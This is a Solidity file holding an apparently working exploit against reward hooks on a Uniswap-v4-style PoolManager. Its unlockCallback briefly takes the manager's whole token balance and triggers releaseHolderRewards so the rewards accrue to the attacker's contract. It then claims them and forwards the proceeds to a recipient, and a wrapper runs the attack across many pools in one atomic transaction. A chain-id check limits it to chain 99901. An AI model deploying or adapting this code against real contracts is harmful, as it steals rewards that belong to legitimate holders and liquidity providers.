// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

interface IERC20C { function balanceOf(address) external view returns (uint256); function transfer(address,uint256) external returns (bool); }
interface ITokenRewards { function rewardsOf(address) external view returns (uint256); }
interface IHookC { function releaseHolderRewards(bytes32) external; function claimRewards(address,address) external; }
interface IPMC { function unlock(bytes calldata) external returns (bytes memory); function take(address,address,uint256) external; function sync(address) external; function settle() external payable returns (uint256); }

/// @notice Claimer contract. Must be an already-deployed contract before PM.unlock
/// (so PoolManager can call unlockCallback). Constructed and invoked atomically by BoxaRunner.
contract BoxaClaimer {
    address constant PM = 0x06C63714fBf1F5753017123E2FcfdEde4540B2c4;
    address payable public immutable owner;
    address payable public immutable recipient;
    uint256 public totalAttacks;
    address activeHook; address activeToken; address activeCur0; bytes32 activePid;
    event Claimed(uint256 indexed index, address indexed hook, address token, address cur0, uint256 gain);

    receive() external payable {}

    constructor(address payable _recipient) {
        require(block.chainid == 99901, "WRONG_CHAIN");
        require(_recipient != address(0), "ZERO_RECIPIENT");
        owner = payable(msg.sender);
        recipient = _recipient;
    }

    function attackMany(address[] calldata hooks, address[] calldata tokens, address[] calldata cur0s, bytes32[] calldata pids) external {
        require(msg.sender == owner, "ONLY_OWNER");
        require(hooks.length == tokens.length && tokens.length == cur0s.length && cur0s.length == pids.length, "LENGTH");
        for (uint256 i = 0; i < pids.length; i++) {
            uint256 gain = _attackOne(hooks[i], tokens[i], cur0s[i], pids[i]);
            emit Claimed(i, hooks[i], tokens[i], cur0s[i], gain);
        }
    }

    function _attackOne(address hook, address token, address cur0, bytes32 pid) internal returns (uint256 gain) {
        activeHook = hook; activeToken = token; activeCur0 = cur0; activePid = pid;
        uint256 balBefore = cur0 == address(0) ? address(this).balance : IERC20C(cur0).balanceOf(address(this));
        IPMC(PM).unlock("");
        uint256 credit = ITokenRewards(token).rewardsOf(address(this));
        if (credit > 0) IHookC(hook).claimRewards(token, address(this));
        totalAttacks++;
        uint256 balAfter = cur0 == address(0) ? address(this).balance : IERC20C(cur0).balanceOf(address(this));
        if (balAfter > balBefore) {
            gain = balAfter - balBefore;
            if (cur0 == address(0)) {
                (bool ok,) = recipient.call{value: gain}("");
                require(ok, "NATIVE_SEND");
            } else {
                require(IERC20C(cur0).transfer(recipient, gain), "ERC20_SEND");
            }
        }
    }

    function unlockCallback(bytes calldata) external returns (bytes memory) {
        require(msg.sender == PM, "NOT_PM");
        uint256 bal = IERC20C(activeToken).balanceOf(PM);
        IPMC(PM).take(activeToken, address(this), bal);
        IHookC(activeHook).releaseHolderRewards(activePid);
        IPMC(PM).sync(activeToken);
        require(IERC20C(activeToken).transfer(PM, bal), "RETURN_FAIL");
        IPMC(PM).settle();
        return "";
    }
}

/// @notice Single-transaction atomic wrapper. Its constructor deploys BoxaClaimer (runtime code
/// exists before attackMany is called) and executes all captures, so there is no window between
/// deployment and claim. All proceeds are forwarded to `owner`.
contract BoxaRunner {
    constructor(address payable owner, address[] memory hooks, address[] memory tokens, address[] memory cur0s, bytes32[] memory pids) {
        require(block.chainid == 99901, "WRONG_CHAIN");
        BoxaClaimer claimer = new BoxaClaimer(owner);
        claimer.attackMany(hooks, tokens, cur0s, pids);
    }
}
